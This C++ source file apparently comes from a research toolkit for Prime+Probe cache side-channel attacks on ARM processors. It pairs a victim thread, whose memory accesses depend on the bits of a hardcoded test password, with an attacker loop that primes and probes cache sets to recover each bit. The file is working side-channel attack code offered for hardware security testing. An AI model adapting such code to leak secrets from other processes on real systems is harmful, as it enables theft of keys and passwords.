

extern "C"{
    #include "ppc/pp.h"
    #include "ppc/arm/mutex.h"
}
#include <vector>
#include <cstdlib>
#include <cstring>
#include <array>
#include "stdio.h"
#include <thread>
#include <pthread.h>
#include <algorithm>
#include <mutex>
#include "attack/main.hh"
#include <random>
#include <map>
extern "C"{
    void increase_priority();
    void restore_priority();
    void flush_all_caches(void);
    void attack_opti_mod(const char* en);

}

//the goal of this function is to test attackacbility of hardware

char* weak_address;
PpAddr_t weak_paddr;
uint16_t weak_index;

PpTask_t* victim_task;
PpPrime_t* victim_signal;

using victim_op_t=void(void);
victim_op_t* victim_op;


void victim_op_dflt(){
    asm volatile("ISB\nLDR x0,[%0]\nDSB SY\nISB\n"::"r"(weak_address):"x0");
}
void victim_op_nop(){
    asm volatile("ISB\n");
    asm volatile(".align 5\n NOP\n.align 5\n");
    asm volatile("LDR x0,[%0]\n"::"r"(weak_address):"x0");
    asm volatile("DSB SY\nISB\n");
}
void victim_op_autolock(){
    asm volatile("DSB SY\nISB\n":);
    asm volatile("LDR x0,[%0]\n"::"r"(weak_address):"x0");
    asm volatile("DSB SY\nISB\n ":);
    asm volatile("dc civac,%0\n"::"r"(weak_address):);
    asm volatile("DSB SY\nISB\n":);
}
void victim_op_autolock_dirty(){
    asm volatile("DSB SY\nISB\n":);
    asm volatile("STR x0,[%0]\n"::"r"(weak_address):"x0");
    asm volatile("DSB SY\nISB\n ":);
    asm volatile("dc civac,%0\n"::"r"(weak_address):);
    asm volatile("DSB SY\nISB\n":);
}
void victim_clean_op_autolock(){
    asm volatile("ISB\n DSB SY\n":);
    asm volatile("dc civac,%0\n"::"r"(weak_address):);
    asm volatile("ISB\n DSB SY\n":);
}
void victim_op_l2_forced(){
    asm volatile("dc civac,%0\n"::"r"(weak_address):);
    asm volatile("ISB\n DSB SY\n":);
    asm volatile("LDR x0,[%0]\n"::"r"(weak_address):"x0");
}
void nop(){
    asm volatile("DSB SY\n ISB\n":);
}
template<int16_t s_count>
void victim_signal_count(){
    PpPrime_prime_signal(victim_signal,s_count);
}
std::map<std::string,victim_op_t*> victim_op_map={
    {"nop",nop},
    {"default",victim_op_dflt},
    {"autolock",victim_op_autolock},
    {"autolock_dirty",victim_op_autolock_dirty},
    {"victim_1",victim_signal_count<1>},
    {"victim_2",victim_signal_count<2>},
    {"victim_3",victim_signal_count<3>},
    {"victim_4",victim_signal_count<4>},
    {"victim_5",victim_signal_count<5>},
    {"victim_6",victim_signal_count<6>},
    {"victim_7",victim_signal_count<7>},
    {"victim_8",victim_signal_count<8>},
    {"victim_9",victim_signal_count<9>},
    {"victim_a",victim_signal_count<10>},
    {"victim_b",victim_signal_count<11>},
    {"victim_c",victim_signal_count<12>},
    {"victim_d",victim_signal_count<13>},
    {"victim_e",victim_signal_count<14>},
    {"victim_f",victim_signal_count<15>},
    {"victim_nop",victim_op_nop}
};


#define VICTIM_OP victim_op
#define VICTIM_CLEAN_OP nop
#define ABNORMAL 30000
//#define ASSOC ta->llc->assoc
#define P(i) p##i 
#define PRIME_DECLARE(i) PpPrime_t *P(i)=NULL;
#define PRIME_INIT(i,pa_vic,assoc) P(i)=PpTask_new_prime(ta,pa_vic,assoc,L1_ALIAS);
#define PRIME_PRIME(i)  if(P(i)!=NULL)P(i)=PpPrime_prime(P(i));
#define PRIME_PROBE_EX(i,res_it)  P(i)=PpResult_probe_and_extract(res_it,P(i),ABNORMAL);
#define PRIME_PROBE_EX_fw(i,res_it)  PpResult_probe_and_extract(res_it,P(i),ABNORMAL);
#define PRIME_PROBE_rev(i)  P(i)=PpPrime_probe(P(i),-1);
#define PRIME_PROBE_fw(i) PpPrime_probe(P(i),-1);
#define PRIME_PROBE_rev_fw(i,rev) if(rev)P(i)=PpPrime_probe(P(i),-1);else PpPrime_probe(P(i),-1);
#define PRIME_FLUSH(i) PpPrime_flushC(P(i));
//probiong method selection
#define PRIME_PROBE(i) PRIME_PROBE_fw(i);


typedef uint32_t password_t;
 password_t password=0b00000110110010101010011011111010;

void exit_run(int);
void auto_attack_loop(PpTask_t* ta,password_t pw,bool no_victim);
void auto_attack_x_loop(PpTask_t* ta,password_t pw,bool no_victim);
void launch_vic_thread(int cpu_n,password_t* pw_ptr,bool no_victim);
//from caches.cpp
PpCacheDescr_t* get_caches_struct();

PpFullResult_t auto_res_array[16];

inline int pw_bit(password_t pw,int i){
    return (pw>>(i%(sizeof(pw)*8)))&0x1;
}

int auto_attack(bool x_mode,bool no_victim){
    int curr_cpu=sched_getcpu();
    printf("AUTO_MODE: SELF TEST\n");
    printf("attack on cpu=%i\n",curr_cpu);
    printf("no_victim_mode=%i\n",no_victim);
    printf("x_mode=%i\n",x_mode);
    printf("reverse=%i\n",REVERSE);
    printf("victim_op=%s\n",AUTO_VICTIM_MODE.c_str());
    if(AUTO_BIT_COUNT==0){
        AUTO_BIT_COUNT=sizeof(password_t)*8;
    }
    printf("AUTO_BIT_COUNT=%u\n",AUTO_BIT_COUNT);
    
    PpInfo_probe();
    victim_op=victim_op_map[AUTO_VICTIM_MODE];
    weak_address=(char*)malloc(AUTO_OFFSET*64+64);
    for(size_t i=0;i<AUTO_OFFSET*64;i++){
        weak_address[i]=0xaa;
    }
    weak_address+=AUTO_OFFSET*64;
    *weak_address=42;
    PpCacheDescr_t* caches;
    weak_paddr=ppVirt_to_Phys((void*)weak_address);
    
    caches=get_caches_struct();
    //PpCacheDescr_dbg(caches);
    PpTask_t* ta=PpTask_create(caches);
    victim_task=PpTask_create(caches);
    weak_index=(uint16_t)PpCacheDescr_index(ta->llc,weak_paddr);
    if(curr_cpu<4){
        PpPrime_res_color_low=100;
        PpPrime_res_color_high=180;
    }
    //overinding cumulated ASSOC
    if(ASSOC>ta->cumulated_assoc){
        ta->cumulated_assoc=ASSOC;
        victim_task->cumulated_assoc=ASSOC;
    }
    //allocating PRIME TABLE
    PpTask_allocate(ta,PP_FALSE);
    //only allocate if needed
    std::vector<std::string>v={"victim_1","victim_2","victim_3","victim_4","victim_5","victim_6","victim_7"
    ,"victim_8","victim_9","victim_a","victim_b","victim_c","victim_d","victim_e","victim_f"};
    if(std::find(v.begin(),v.end(),AUTO_VICTIM_MODE)!=v.end()){
        PpTask_allocate(victim_task,PP_FALSE);
        victim_signal=PpTask_new_prime(victim_task,weak_paddr,ASSOC,0);
    }
    PpTask_dbg(ta);//also display cache info
    if(x_mode){
        launch_vic_thread(VICTIM_THREAD,&password,no_victim);
        auto_attack_x_loop(ta,password,no_victim);
    }else{    
        printf("victim is :%lx[%lx]>cid=%hx\n",
        (PpAddr_t)weak_address,
        weak_paddr,weak_index);
        auto_attack_loop(ta,password,no_victim);
    }
    exit_run(1);
    return 0;
}
unsigned int myrand(){
    return rand();
}

PP_CACHE_ALIGNED void auto_attack_loop(PpTask_t* ta,password_t pw,bool no_victim){
    increase_priority();
    PP_TIMING_INIT();
    PP_TIMING_START();
    //attack_opti_mod("1");
    flush_all_caches();
    PpResult_t res;
    PpResult_init(&res);
    PRIME_DECLARE(0);
    //PRIME_INIT(0,weak_paddr,ta->llc->assoc);
    PRIME_INIT(0,weak_paddr,ASSOC);

    //SHUFFLE is a bad idea with PSEUDO Tree LRU as it mess the
    //arrow in the tree us and doesn't ensure that it's
    //always the same entry that get evicted by the victim
    //PpPrime_shuffle(P(0),ASSOC,myrand);
    //PpPrime_dbg(P(0),ta->llc);
    
    flush_all_caches();
    PRIME_PRIME(0);
    PRIME_PROBE_rev_fw(0,REVERSE);
    //everything is ready
    if(no_victim)
        pw=0;
    for(size_t i=0;i<(AUTO_BIT_COUNT);i++){
        if(pw_bit(pw,i)){
            VICTIM_OP();
        }else{
            VICTIM_CLEAN_OP();
        }
        PRIME_PROBE_rev_fw(0,REVERSE);
        printf("pass[%li]=%i\n",i,pw_bit(pw,i));
        PpPrime_res(P(0)->head,PP_TRUE);
        PRIME_PROBE_rev_fw(0,REVERSE);
    }
    //attack_opti_mod("0");
    restore_priority();
}

PP_CACHE_ALIGNED PpMutex_t victim_m = PP_INIT_MUTEX;
PP_CACHE_ALIGNED PpMutex_t attack_m = PP_INIT_MUTEX;
volatile bool victim_event=false;
PP_CACHE_ALIGNED PP_NOINLINE void sync_victim(void){
    //fflush(stdout);
    victim_event=true;
    PpMutex_unlock(&victim_m);//victim_m.unlock();
    
    PpMutex_lock(&attack_m);//attack_m.lock();
}

PP_CACHE_ALIGNED PP_NOINLINE void wait_victim(void){
    //fflush(stdout);
    while(!victim_event){;}
    PpMutex_lock(&victim_m);//victim_m.lock();
    victim_event=false;
    PpMutex_unlock(&attack_m);//attack_m.unlock();
    
}
volatile bool attack_event=false;
PP_CACHE_ALIGNED PP_NOINLINE void sync_attack(void){
    //fflush(stdout);
    attack_event=true;
    PpMutex_lock(&victim_m);//victim_m.lock();
    PpMutex_unlock(&attack_m);//attack_m.unlock();
    
}
PP_CACHE_ALIGNED PP_NOINLINE void wait_attack(void){
    //fflush(stdout);
    while(!attack_event){;}
    PpMutex_unlock(&victim_m);//victim_m.unlock();

    PpMutex_lock(&attack_m);//attack_m.lock();
    attack_event=false;
}
pthread_t victim_pthread;
void* victim_thread(void* param_ptr);
struct victim_param{
    password_t pw;
    bool no_victim;
};
victim_param vic_param;
void launch_vic_thread(int cpu_n, password_t* pw_ptr,bool no_victim){

    pthread_attr_t th_attr;
    pthread_attr_init(&th_attr);
    cpu_set_t cpuset;
    CPU_ZERO(&cpuset);
    CPU_SET(cpu_n,&cpuset);
    pthread_attr_setaffinity_np(&th_attr,sizeof(cpu_set_t),&cpuset);
    vic_param={*pw_ptr,no_victim};
    pthread_create(&victim_pthread,&th_attr,victim_thread,&vic_param);
    //pthread_join(victim_pthread,NULL);
}

PP_CACHE_ALIGNED void* victim_thread(void* param_ptr){
    victim_param param=*(victim_param*)param_ptr;
    password_t pw=param.pw;
    bool no_victim=param.no_victim;
    //attack_opti_mod("2");
    flush_all_caches();
    printf("victim is :%lx[%lx]>id=%hx on cpu=%i\n",
        (PpAddr_t)weak_address,
        weak_paddr,weak_index,
        sched_getcpu());
    wait_attack();
    if(no_victim)
        pw=0;
    for(size_t i=0;i<(AUTO_BIT_COUNT);i++){
        //printf("pass[%li]=%i\n",i,pw&0x1);
        if(pw_bit(pw,i)){
           VICTIM_OP();
        }else{
            VICTIM_CLEAN_OP();
        }
        sync_victim();
        wait_attack();
    }
    //attack_opti_mod("0");
    //wait_attack();
    return nullptr;
}
PP_CACHE_ALIGNED void auto_attack_x_loop(PpTask_t* ta,password_t pw,bool no_victim){
    
    increase_priority();
    PP_TIMING_INIT();
    PP_TIMING_START();
    //attack_opti_mod("1");
    flush_all_caches();
    PpResult_t res;
    PpResult_init(&res);
    PRIME_DECLARE(0);
    
    //PRIME_INIT(0,weak_paddr,A);
    PRIME_INIT(0,weak_paddr,ASSOC);
    if(TLRU_SHUFFLE)
        PpPrime_tlru_shuffle(P(0));
    else if(NORMAL_SHUFFLE){
        PpPrime_shuffle(P(0),ASSOC,myrand);//putting shuffle back
    }
    PRIME_PRIME(0);
    flush_all_caches();
    PRIME_PROBE_rev_fw(0,REVERSE);
    PpPrime_res(P(0),PP_TRUE);
    fflush(stdout);
    PRIME_PROBE_rev_fw(0,REVERSE);
    sync_attack();
    for(size_t i=0;i<(AUTO_BIT_COUNT);i++){
        wait_victim();
        PRIME_PROBE_rev_fw(0,REVERSE);
        printf("pass[%li]=%i\n",i,pw_bit(pw,i));
        PpPrime_res(P(0)->head,PP_TRUE);
        fflush(stdout);
        //PpCacheDescr_clean_allway(ta->llc,weak_index);
        PRIME_PROBE_rev_fw(0,REVERSE);
        sync_attack();
    }
    //attack_opti_mod("0");
    restore_priority();
}
